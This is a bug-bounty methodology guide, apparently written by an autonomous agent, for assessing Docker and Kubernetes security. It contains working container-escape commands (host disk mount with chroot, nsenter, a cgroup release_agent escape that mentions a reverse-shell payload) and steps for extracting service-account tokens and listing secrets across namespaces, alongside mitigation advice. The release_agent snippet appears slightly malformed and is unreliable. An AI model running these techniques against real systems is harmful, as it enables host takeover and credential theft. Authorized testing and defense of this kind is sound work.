# Docker & Kubernetes Security Assessment

**Category:** Infrastructure Security
**Created on:** 2026-07-06
**Author:** Autonomous Bug-Bounty Agent

---

## 1. Scope & Prerequisites
- Target must be in-scope according to the program's scope file.
- Required permissions: Explicit written authorization to test containerized environments. Do NOT disrupt production workloads.
- Legal note: [Reference to program's authorized testing policy]

## 2. Overview
Container environments introduce unique attack surfaces: shared kernel primitives, overly permissive RBAC, and misconfigured pod security contexts. Attackers can escape containers via privileged mode, host PID/IPC namespace sharing, or cgroup device abuse. In Kubernetes, weak RBAC, exposed etcd, and over-privileged service accounts enable cluster-wide compromise. This guide covers the most impactful container escape vectors and K8s post-exploitation techniques seen in real bug bounty programs.

## 3. Required Tools & Versions

| Tool | Minimum Version | Install Command | Official Source |
|------|----------------|----------------|-----------------|
| Deepce | Latest | `wget https://github.com/stealthcopter/deepce/raw/main/deepce.sh && chmod +x deepce.sh` | [GitHub](https://github.com/stealthcopter/deepce) |
| kube-bench | v0.6.0 | `curl -L https://github.com/aquasecurity/kube-bench/releases/download/v0.6.0/kube-bench_0.6.0_linux_amd64.tar.gz -o kube-bench.tar.gz && tar xzf kube-bench.tar.gz` | [GitHub](https://github.com/aquasecurity/kube-bench) |
| kube-hunter | v0.6.0 | `pip install kube-hunter` | [GitHub](https://github.com/aquasecurity/kube-hunter) |
| kubectl | v1.28+ | `curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl" && chmod +x kubectl` | [K8s.io](https://kubernetes.io/docs/tasks/tools/) |
| crictl | v1.24+ | `VERSION="v1.24.0"; wget https://github.com/kubernetes-sigs/cri-tools/releases/download/$VERSION/crictl-$VERSION-linux-amd64.tar.gz && tar zxvf crictl-$VERSION-linux-amd64.tar.gz` | [GitHub](https://github.com/kubernetes-sigs/cri-tools) |

## 4. Step-by-Step Procedure

### 4.1 Container Escape – Privileged Mode
1. Identify privileged containers:
   ```bash
   cat /proc/1/status | grep CapEff
   # If cap_effective contains 0000003fffffffff, container is privileged
   ```
2. Mount host filesystem:
   ```bash
   mkdir /tmp/host && mount /dev/sda1 /tmp/host && chroot /tmp/host
   ```
3. Use Deepce for automated enumeration:
   ```bash
   ./deepce.sh --quick
   ```

### 4.2 Container Escape – /proc Breakout (without --privileged)
1. Check for `SYS_PTRACE` capability and host PID sharing:
   ```bash
   cat /proc/1/environ | tr '\0' '\n'
   nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
   ```

### 4.3 Container Escape – cgroup/device abuse
1. Check if cgroup v1 is available and writable:
   ```bash
   ls -la /sys/fs/cgroup/
   ```
2. Escape via release_agent (if cgroup is writable):
   ```bash
   mkdir /sys/fs/cgroup/x
   echo 1 > /sys/fs/cgroup/x/notify_on_release
   host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
   echo "$host_path/exploit" > /sys/fs/cgroup/release_agent
   # Create /exploit with reverse shell payload
   sh -c "echo \$\$ > /sys/fs/cgroup/x/cgroup.procs"
   ```

### 4.4 K8s API Enumeration – RBAC
1. Check your pod's service account:
   ```bash
   kubectl auth can-i --list 2>/dev/null || \
   curl -k -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" \
     https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1
   ```
2. List secrets in all namespaces:
   ```bash
   for ns in $(kubectl get ns -o jsonpath='{.items[*].metadata.name}'); do
     kubectl get secrets -n $ns
   done
   ```

### 4.5 Service Account Token Extraction
1. Read the token directly:
   ```bash
   TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
   CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
   NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
   curl -k --header "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/$NAMESPACE/secrets
   ```

### 4.6 kube-hunter & kube-bench Automation
1. Run kube-hunter from inside a pod:
   ```bash
   kube-hunter --pod --cidr 10.0.0.0/8
   ```
2. Run kube-bench on a node (if node access obtained):
   ```bash
   ./kube-bench --config-dir cfg --config cfg/config.yaml
   ```

> **Tip:** Always check `hostNetwork: true` and `hostPID: true` in pod specs. Many K8s bug bounties require the service account to have `list` + `get` secrets permissions. Use `kubectl auth can-i --list` as your first command.

## 5. Verification & Validation
- **Container escape success:** You can read `/etc/shadow` on the host or write files to the host filesystem.
- **K8s RBAC abuse:** Successful retrieval of a secret from another namespace confirms privilege escalation.
- **kube-hunter output:**
  ```
  [+] KubeHunter Report
  [+] Vulnerability: Access to API using service account token
  [+] Node: 10.0.0.12:6443
  [+] Description: The API is accessible using the service account token of a pod
  ```
- **Deepce sample output (redacted):**
  ```
  [*] Checking docker socket: /var/run/docker.sock - ACCESSIBLE
  [*] Attempting to run docker container with host mount
  [*] Escalated to host with uid 0
  ```

## 6. Impact Assessment
- **CWE:** CWE-250 (Execution with Unnecessary Privileges), CWE-269 (Improper Privilege Management), CWE-284 (Improper Access Control)
- **CVSS:** 7.8–9.9 (AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H for container escapes; AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H for K8s API compromise with secrets access)
- **Real-world consequences:** Full host/node compromise, cluster-wide privilege escalation, lateral movement to cloud metadata service, data exfiltration from all namespaces.

## 7. Mitigation & Defense Recommendations
- **Short-term:** Remove `--privileged` flags, drop ALL capabilities, enforce `readOnlyRootFilesystem: true`, use `securityContext.runAsNonRoot: true`, restrict service account permissions via RBAC.
- **Long-term:** Deploy OPA/Gatekeeper or Kyverno admission controllers, enforce Pod Security Standards (restricted profile), enable Kubernetes audit logging, use runtime security tools (Falco, AppArmor, Seccomp profiles), rotate service account tokens regularly.

## 8. Rule Mapping

| Internal Rule ID | Description |
|------------------|-------------|
| Rule-3.1 | Authorized testing only — do not exploit containers without explicit scope inclusion |

## 9. References
[^1]: OWASP Docker Top 10 — [https://owasp.org/www-project-docker-top-10/](https://owasp.org/www-project-docker-top-10/), accessed 2026-07-06.
[^2]: kube-bench — [https://github.com/aquasecurity/kube-bench](https://github.com/aquasecurity/kube-bench), accessed 2026-07-06.
[^3]: Deepce (Docker Enumeration, Escalation & Container Escapes) — [https://github.com/stealthcopter/deepce](https://github.com/stealthcopter/deepce), accessed 2026-07-06.
[^4]: kube-hunter — [https://github.com/aquasecurity/kube-hunter](https://github.com/aquasecurity/kube-hunter), accessed 2026-07-06.
[^5]: Kubernetes Documentation: Pod Security Standards — [https://kubernetes.io/docs/concepts/security/pod-security-standards/](https://kubernetes.io/docs/concepts/security/pod-security-standards/), accessed 2026-07-06.
